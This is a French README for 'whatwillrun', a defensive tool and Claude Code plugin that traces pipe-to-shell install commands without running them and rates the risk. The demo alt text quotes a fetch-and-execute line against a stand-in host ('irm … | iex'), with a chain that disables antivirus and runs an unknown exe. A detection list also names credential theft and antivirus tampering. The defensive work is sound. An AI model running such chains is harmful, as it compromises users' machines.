<div align="center">

# whatwillrun

**Voir ce qui va vraiment s'exécuter avant de coller une commande.**

[![PyPI](https://img.shields.io/pypi/v/whatwillrun)](https://pypi.org/project/whatwillrun/) [![Python](https://img.shields.io/pypi/pyversions/whatwillrun)](https://pypi.org/project/whatwillrun/) [![CI](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml/badge.svg)](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml) [![Licence : MIT](https://img.shields.io/badge/licence-MIT-blue)](LICENSE)

[Installer](#installer) · [Utiliser](#utiliser) · [Avec Claude Code](#avec-claude-code) · [Ce qu'il repère](#ce-quil-repère) · [Fiabilité](#fiabilité) · [Limites](#limites) · [Vie privée](#vie-privée) · [English](README.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.fr.svg">
  <img src="docs/demo.fr.svg" width="100%" alt="La caméra tombe dans la commande irm https://setup.example/ps | iex. Dans l'adresse se trouve un script PowerShell chiffré, qui en cache un deuxième, qui lance update.ps1 en administrateur dans une fenêtre cachée. Ce script est chiffré lui aussi : il demande à l'antivirus d'ignorer un dossier et y ouvre 1.exe, un programme inconnu de VirusTotal. Un panneau STOP couvre l'écran, puis les sept étapes et les quatre raisons s'affichent.">
</picture>

<sub>Copie inoffensive d'une vraie campagne, répandue par de faux projets GitHub. Le site n'existe pas et les programmes sont quelques zéros.</sub>

</div>

`irm … | iex` et `curl … | sh` lancent un script que vous n'avez pas lu. Souvent, ce script va en chercher un autre, qui va chercher un programme. whatwillrun suit toute la chaîne sans rien lancer, montre chaque étape et d'où elle vient, puis répond **STOP**, **À VÉRIFIER** ou **RIEN TROUVÉ**.

- Il lit PowerShell, sh, bash et les fichiers batch comme le ferait le vrai interpréteur, mais sur un ordinateur imaginaire.
- Il ouvre le code caché en base64, gzip, XOR ou AES, et les commandes coupées en morceaux pour échapper à une recherche.
- Il accepte une commande, une adresse, un projet GitHub, un fichier ou une empreinte SHA-256.
- Il dit ce qu'il n'a pas pu vérifier, et n'écrit jamais « sûr ».
- Il marche sous Windows, macOS et Linux, en français et en anglais, sans compte ni clé.

Avec [Claude Code](#avec-claude-code), il vérifie aussi les fichiers, les liens, les mails, les paquets, les extensions, les skills et les serveurs MCP, et vous voyez l'analyse avancer étape par étape.

## Installer

Avec [uv](https://docs.astral.sh/uv/) ou [pipx](https://pipx.pypa.io/), et Python 3.11 ou plus récent :

```sh
uv tool install whatwillrun
```

```sh
pipx install whatwillrun
```

Pour l'essayer une fois sans l'installer, tapez `uvx whatwillrun`.

## Utiliser

Mettez la commande entre guillemets :

```console
$ whatwillrun "curl -fsSL https://bun.sh/install | bash"
Lecture des adresses trouvées. Leurs propriétaires peuvent voir que quelqu'un regarde (--offline pour l'éviter).
RIEN TROUVÉ. J'ai suivi toutes les étapes et rien n'est ressorti.

Ce qui va s'exécuter
   1. votre commande
   2.   install (script shell)  7,6 Ko
        https://bun.sh/install
   3.     bun (programme)       80 Mo, dans bun-linux-x64.zip
          https://github.com/oven-sh/bun/releases/latest/download/bun-linux-x64.zip
      2 étape(s) de plus dans du code que cette commande n'atteindrait pas

D'où ça vient
  - bun.sh
  - oven-sh/bun : 97 554 étoiles, créé en 2021, propriétaire suivi par 3 869 personnes

Pas vérifié
  - bun : je ne l'ai ni ouvert ni lancé. J'ai seulement comparé son empreinte.
  - VirusTotal n'a pas été consulté : définissez VT_API_KEY (gratuite) pour comparer les empreintes.

À faire
  Ce n'est pas une garantie : vérifiez que l'adresse est bien celle du projet que vous voulez.
```

Avec une commande douteuse, tapez `whatwillrun` tout seul, puis collez la commande quand il la demande. De cette façon, rien de ce qu'elle contient n'atteint votre terminal. Si vous oubliez les guillemets, votre terminal lance ce qui suit le `|`.

Pour voir à quoi ressemble un STOP, lisez [la réponse entière à la commande de l'animation](docs/answer.fr.md).

L'outil accepte aussi une adresse, un projet GitHub ou un fichier :

```sh
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

### Les trois réponses

| Réponse | Code de sortie | Sens |
|---|:-:|---|
| STOP | 2 | Il fait quelque chose qu'un installateur ordinaire n'a aucune raison de faire. |
| À VÉRIFIER | 1 | Un point est étrange, ou une étape n'a pas pu être suivie. La réponse dit lequel. |
| RIEN TROUVÉ | 0 | Chaque étape a été suivie ou reconnue, et rien n'est ressorti. Ce n'est pas une garantie. |

Le code 3 veut dire que le contrôle lui-même a échoué.

### Options

| Option | Effet |
|---|---|
| `--deep` | Cherche la raison d'une alerte (voir plus bas) |
| `--infected` | Dit quoi faire si vous avez déjà lancé la commande |
| `--json` | Donne le rapport complet en JSON |
| `--offline` | Lit seulement le texte et ne contacte personne |
| `--lang fr`, `--lang en` | Choisit la langue de la réponse (par défaut, celle de votre système) |
| `--shell powershell`, `shell` ou `batch` | Corrige le langage de la commande quand l'outil l'a mal deviné |

### Est-ce une fausse alerte ?

Les antivirus accusent souvent des outils honnêtes. `--deep` regarde si les grands antivirus sont d'accord, si le nom qu'ils donnent est celui du projet lui-même, et si le fichier a été publié par le compte qui publiait déjà les versions précédentes.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

Il faut une [clé VirusTotal](#clés-facultatives) : sans sa réponse, un STOP reste un STOP.

Si tout cela explique l'alerte, le STOP devient À VÉRIFIER, avec l'explication. Il ne devient jamais RIEN TROUVÉ. Ce qui est écrit dans un script, comme un antivirus coupé ou des mots de passe volés, n'est jamais excusé, quel que soit son auteur. Une signature valide ou un bac à sable qui dit « inoffensif » ne comptent pas non plus en sa faveur, parce que j'ai mesuré que des malwares les ont aussi.

### Clés facultatives

Les trois sont gratuites et lues dans l'environnement.

| Variable | Ce qu'elle ajoute |
|---|---|
| `VT_API_KEY` | Ce que les antivirus de [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key) disent d'un programme |
| `ABUSECH_AUTH_KEY` | La collection de malwares de [MalwareBazaar](https://auth.abuse.ch/), pour un usage non commercial seulement |
| `GITHUB_TOKEN` | Plus de 60 questions par heure à GitHub |

## Avec Claude Code

Le dépôt est aussi un plugin. Donnez à Claude ce qui vous paraît louche et demandez « c'est sûr ? » :

```text
/plugin marketplace add a12-shift/whatwillrun
/plugin install whatwillrun@whatwillrun
```

| Vous donnez | Ce qui est regardé |
|---|---|
| Un fichier | Son vrai type, ce qu'il cache, sa signature, ce que son code sait faire, ce qu'il lance quand on l'ouvre (macros, raccourcis, actions d'un PDF) |
| Un lien | Les noms imités, les listes de sites dangereux, l'âge et le propriétaire du site, ce que la page demande. La page est lue, jamais ouverte dans un navigateur |
| Une commande | Toute la chaîne, comme plus haut, puis chaque fichier qu'elle va chercher |
| Un projet, un paquet, une extension, une skill, un serveur MCP | Ce qui se lance à l'installation, les ordres cachés pour une IA, les noms qui en copient un autre, les droits demandés, un retrait éventuel par le magasin |

### Vous voyez la route

Un panneau s'ouvre à côté de la conversation et se remplit pendant l'analyse : l'étape en cours, l'outil ou la source utilisés, ce qu'ils ont répondu, ce qui n'a pas pu être vérifié. La même chose est gardée dans une page, avec les preuves et la liste de ce qui a quitté votre ordinateur. L'analyse y reste après un `/clear`, et `/route` rouvre le panneau.

1. **Identifier** : ce que c'est vraiment, quel que soit son nom.
2. **Ouvrir** : les archives, les installateurs et les documents sont démontés. Rien n'est lancé.
3. **Déjà connu** : les empreintes et les noms sont comparés à des sources publiques.
4. **Lire** : des règles et des outils lisent le contenu, puis Claude lit les endroits qu'ils désignent.
5. **Origine** : qui le publie, depuis quand, et si c'est bien le vrai.
6. **Juger** : une preuve, ou deux signes sérieux de genres différents, donnent STOP. Une source qui ne répond pas, ou un contenu illisible, interdit RIEN TROUVÉ.

Claude peut rendre la réponse plus sévère. Il ne peut pas l'adoucir sans écrire une raison, que vous voyez dans le rapport, et il ne peut jamais écarter une preuve ni l'avis des antivirus.

### Il apprend

- **Sur votre ordinateur.** Chaque vérification est retenue : ce qui a été jugé STOP le reste, et « la dernière fois, ça allait » ne compte jamais. Quand Claude trouve en lisant ce qu'aucune étape n'avait vu, il peut écrire une règle qui servira aux vérifications suivantes. Cette règle doit reconnaître le piège, et elle est refusée si elle sonne aussi sur des fichiers ordinaires de votre ordinateur.
- **Avec vous.** Dites qu'une réponse était fausse, et pourquoi. La prochaine vérification de la même chose en tient compte.
- **Pour tout le monde, si vous voulez.** Le plugin sait écrire un signalement à partir de ce qu'il a appris, sans votre nom, vos dossiers ni vos adresses privées. Vous le lisez, et c'est vous qui appuyez sur le bouton. J'en fais un test et une correction, et la version suivante l'apporte à tout le monde. Claude Code ne met pas ces plugins à jour tout seul : tapez `/plugin`, ouvrez **Marketplaces**, choisissez whatwillrun et activez la mise à jour automatique.

Une leçon peut rendre une réponse plus sévère, jamais plus douce. Sinon, l'auteur d'un piège n'aurait qu'à apprendre à l'outil que son piège est sans danger.

### Outils et sources

Ce sont des outils qui existent déjà, dans une version fixe. Chaque téléchargement est comparé à une empreinte écrite dans [tools.json](skills/whatwillrun/references/tools.json), et Claude demande votre accord avant le premier.

| Outil | Ce qu'il fait ici |
|---|---|
| [Detect It Easy](https://github.com/horsicq/Detect-It-Easy) | Reconnaît le vrai type d'un fichier et ce qui protège son code (Windows et macOS) |
| [7-Zip](https://www.7-zip.org/) | Ouvre les archives, les installateurs et les images disque |
| [YARA Forge](https://yarahq.github.io/) avec [YARA-X](https://github.com/VirusTotal/yara-x) | 11 873 règles publiques qui reconnaissent les malwares connus |
| [capa](https://github.com/mandiant/capa) et [FLOSS](https://github.com/mandiant/flare-floss) | Dressent la liste de ce qu'un programme sait faire et du texte qu'il cache |
| [ILSpy](https://github.com/icsharpcode/ILSpy) | Retransforme un programme .NET en code lisible (Windows) |
| [GuardDog](https://github.com/DataDog/guarddog) | Ses règles contre les pièges dans les paquets |
| [oletools](https://github.com/decalage2/oletools), [pefile](https://github.com/erocarrera/pefile), [LnkParse3](https://github.com/Matmaus/LnkParse3) | Documents Office, programmes Windows, raccourcis |
| Microsoft Defender | Analyse le fichier sous Windows, quand il est là |

Les sources ne demandent ni compte ni clé : Team Cymru, Filescan.io, OSV.dev, winget, LOLDrivers, les magasins de npm, PyPI, VS Code, Open VSX et Chrome, urlscan.io, les DNS filtrants de Cloudflare, Control D et AdGuard, six listes publiques de sites dangereux, et les registres qui donnent l'âge d'un site.

VirusTotal est facultatif. Si vous dites oui, il vous donne une identité gratuite prévue pour les agents, avec 1 000 questions par jour pour vous seul. Personne ne partage de limite avec personne, et les autres étapes marchent sans lui.

Il faut [uv](https://docs.astral.sh/uv/). Le panneau demande une version de Claude Code qui sait en afficher. Ailleurs, la page du rapport montre la même chose.

## Ce qu'il repère

| | Par exemple |
|---|---|
| Code caché | chiffré avec sa clé juste à côté, rangé dans une image, envoyé par un serveur DNS, chargé seulement en mémoire |
| Antivirus contourné | antivirus coupé, programme lancé depuis un dossier qu'il a reçu l'ordre d'ignorer, archive dont le mot de passe est dans le script |
| Leurres | faux captchas qui demandent « Windows + R » (ClickFix), noms de site avec des lettres ressemblantes, page qui montre autre chose aux navigateurs |
| Vol | mots de passe, clés ou portefeuilles lus puis envoyés, clavier enregistré, fausse fenêtre de mot de passe |
| Prise de contrôle | contrôle à distance, clé SSH ajoutée pour plus tard, programme qui démarre avec l'ordinateur |
| Dégâts | disque, sauvegardes ou dossiers du système effacés |
| Mauvaise réputation | malware connu, compte GitHub sans aucun passé, signature retirée par celui qui l'avait délivrée |

Les signaux les plus forts donnent STOP à eux seuls. Pour les autres, il en faut deux de genres différents, parce que certains installateurs honnêtes font une de ces choses. La liste complète est dans [docs/signals.md](docs/signals.md) (en anglais).

## Comment ça marche

1. Il retire ce qui cache le texte, comme les caractères invisibles et les lettres d'un autre alphabet.
2. Il lit le script et calcule les variables, les conditions, les fonctions et ce qu'afficheraient `sed`, `grep` ou `awk`.
3. Il va chercher ce que le script serait allé chercher, l'ouvre si c'est encodé ou compressé, et recommence avec.
4. Il compare l'empreinte de chaque programme avec VirusTotal, MalwareBazaar ou le registre gratuit de Team Cymru. Si personne ne connaît le programme, il cherche dans le catalogue de winget le même fichier, ou l'endroit où son éditeur dépose ses programmes.
5. Il pèse les signaux et ce qui manque. Une étape qu'il n'a pas pu suivre interdit la réponse RIEN TROUVÉ.

La commande `whatwillrun` ne contient aucun code capable de lancer un programme ou d'écrire un fichier, et un test le vérifie. Le plugin lance les outils d'analyse de [la liste](#outils-et-sources), git et l'antivirus du système, jamais ce qu'il vérifie.

## Fiabilité

Voici des premiers essais, sur des commandes et des fichiers que l'outil n'avait jamais rencontrés. Pour les programmes et les malwares, il n'a reçu que l'empreinte. Pour les commandes d'installation, chaque programme était déclaré sain, afin de mesurer seulement la lecture des scripts :

| | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Commandes d'installation de projets connus | 62 | 1 | 19 | 42 |
| Programmes officiels, avec les clés | 115 | 2 | 39 | 74 |
| Installateurs Windows officiels, sans clé | 100 | 0 | 42 | 58 |
| Copies inoffensives d'attaques connues | 55 | 11 | 34 | 10 |
| Malwares déjà publiés, avec les clés | 135 | 71 | 63 | 1 |
| Malwares des deux derniers jours, sans clé | 100 | 7 | 93 | 0 |

Ses erreurs : une fausse alerte sur winutil, trois installateurs à RIEN TROUVÉ alors qu'il avait manqué une étape, et onze pièges qu'il n'a pas vus. Je les ai corrigées. Sur les mêmes listes, plus rien de malveillant ne reçoit RIEN TROUVÉ, et deux programmes officiels que beaucoup d'antivirus signalent reçoivent encore STOP. Ces résultats corrigés sont flatteurs : avec un script que l'outil n'a jamais rencontré, attendez-vous plutôt à ceux du tableau.

J'ai ensuite recommencé avec les vraies réponses de VirusTotal et de MalwareBazaar, une fois les règles corrigées :

| Avec les clés gratuites | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Commandes d'installation de projets connus | 103 | 0 | 45 | 58 |
| Installateurs Windows officiels | 100 | 3 | 14 | 83 |
| Malwares des deux derniers jours, VirusTotal seul | 100 | 60 | 40 | 0 |

Attendez-vous donc à voir souvent À VÉRIFIER, même pour de bons projets. Pour la moitié de ces 45 commandes, la seule raison est une version si récente que moins de 10 personnes l'avaient envoyée à VirusTotal : c'était le cas de uv, de Deno et de rclone. L'outil ne peut pas les excuser, car 6 des 100 malwares n'étaient signalés par aucun antivirus non plus.

La méthode, les résultats corrigés et chaque erreur sont dans [docs/measures.md](docs/measures.md) (en anglais). Pour refaire la mesure des attaques, clonez le projet et lancez `uv run python bench/run.py attacks`. Elle ne contacte aucun site et prend une seconde.

## Limites

- Sans Claude Code, il n'ouvre pas les programmes. Si le seul problème est dans un `.exe` tout neuf, vous lirez « inconnu de VirusTotal », ce qui est une raison d'attendre et rien de plus.
- Sans Claude Code, il nomme les paquets npm, pip, winget et Docker sans les ouvrir.
- En Python, JavaScript et VBScript, il cherche seulement des signes connus.
- Il fait confiance au site d'un éditeur que winget connaît depuis un an. Si ce site a été piraté ce matin, le nouveau fichier a l'air normal. La réponse le précise.
- Il ne reconnaît pas toutes les copies d'un projet connu. `--deep` vous prévient quand un projet reprend le nom d'un autre bien plus connu, mais une copie peut choisir un autre nom.
- Rien n'est lancé, même dans un bac à sable. Un programme qui cache assez bien son code reçoit À VÉRIFIER, pas une explication.
- Un site peut envoyer une page à l'outil et une autre à vous. L'outil demande deux fois, comme la commande puis comme un navigateur, et il vous prévient si les réponses diffèrent, mais un attaquant soigneux peut encore choisir selon le pays ou l'heure.

## Vie privée

Il n'y a pas de statistiques, et la commande `whatwillrun` n'écrit rien sur votre disque. VirusTotal, MalwareBazaar et Team Cymru reçoivent des empreintes, jamais de fichier. Les sites de la commande sont vraiment contactés, donc le propriétaire d'un piège peut voir que quelqu'un l'a regardé. `--offline` ne contacte personne.

Le plugin garde ses rapports, ses outils et ce qu'il a appris dans `~/.whatwillrun`, et efface ses copies des fichiers une fois l'analyse finie. Il envoie des empreintes, des noms de sites, de paquets et de projets, et à VirusTotal l'adresse d'un lien, jamais un fichier. Les liens qui ont une partie personnelle, comme un colis ou un mot de passe à changer, ne sont pas visités sans votre accord, et seul le nom de leur site est donné. Quand GitHub ne répond plus aux questions anonymes, il passe par `gh` si vous l'avez et y êtes connecté. Chaque rapport dit ce qui a été demandé, et à qui. Ce que Claude lit part chez Anthropic, comme le reste de la conversation.

<details>
<summary>Qui est contacté, avec quoi et quand</summary>

| Qui | Ce qu'il reçoit | Quand |
|---|---|---|
| Les sites écrits dans la commande et dans ses scripts | Une demande ordinaire, avec votre adresse IP et le nom du programme qui l'aurait faite (PowerShell, curl, un navigateur) | Toujours, sauf avec `--offline` |
| GitHub | Le nom des projets rencontrés en chemin. Avec `--deep`, une recherche des projets du même nom | Pareil |
| VirusTotal | Des empreintes, jamais de fichier | Seulement si vous définissez `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), une collection de malwares | Les empreintes des programmes, jamais de fichier | Seulement si vous définissez `ABUSECH_AUTH_KEY`, quand VirusTotal n'a pas déjà reconnu un malware |
| [Team Cymru](https://hash.cymru.com/), par le DNS de Cloudflare | Les empreintes des programmes, jamais de fichier | Quand VirusTotal n'a pas de clé, plus de réponse pour la journée, ou n'a jamais vu le fichier |
| [winget](https://github.com/microsoft/winget-pkgs), le catalogue de Microsoft | Un téléchargement de son index (4 Mo), puis les fiches de quatre logiciels au plus dont le nom ressemble. GitHub dit depuis quand une fiche existe | Quand aucun antivirus ne signale un programme et que rien ne le garantit |

</details>

## Projets voisins

D'autres outils protègent des mêmes commandes :

- [tirith](https://github.com/sheeki03/tirith) s'installe dans votre terminal et bloque une commande dangereuse quand vous la tapez ou la collez.
- [vet](https://github.com/vet-run/vet) montre ce qui a changé dans un script depuis la dernière fois, le passe dans un linter, puis demande avant de le lancer.
- [soothsay](https://github.com/rijuld/soothsay) dit en anglais simple ce que ferait un script shell, suit les scripts qu'il télécharge, jusqu'à trois niveaux, et peut arrêter un agent.
- [safe](https://github.com/forloopcodes/safe) donne à un installateur une note de risque d'après son code, les failles connues et la réputation de son site.

J'ai écrit whatwillrun parce que je voulais PowerShell en plus du shell, les scripts chiffrés ouverts, la chaîne suivie jusqu'aux programmes, et les erreurs publiées avec les résultats. Contrairement à vet, soothsay et safe, il ne lance jamais la commande à votre place, même après un contrôle.

Ceux-ci regardent autre chose :

- [GuardDog](https://github.com/DataDog/guarddog) regarde dans les paquets PyPI et npm.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) et [repo-forensics](https://github.com/alexgreensh/repo-forensics) lisent les skills d'agents et les serveurs MCP.
- [lurecheck](https://github.com/sadougu/lurecheck) reconnaît les faux projets GitHub.
- [aeppo](https://github.com/emanuellzoe/aeppo) examine un projet avant que vous l'ouvriez, et ce qui est déjà installé.

## Contribuer

Une réponse fausse est ce que vous pouvez m'envoyer de plus utile : [ouvrez un ticket](https://github.com/a12-shift/whatwillrun/issues/new/choose) avec la commande. [CONTRIBUTING.md](CONTRIBUTING.md) explique comment préparer le projet et comment le code est rangé. Si vous avez trouvé une façon de tromper l'outil, lisez d'abord [SECURITY.md](SECURITY.md).

## Licence

[MIT](LICENSE). Les images utilisent la police JetBrains Mono, sous [Open Font License](docs/font-license.txt).
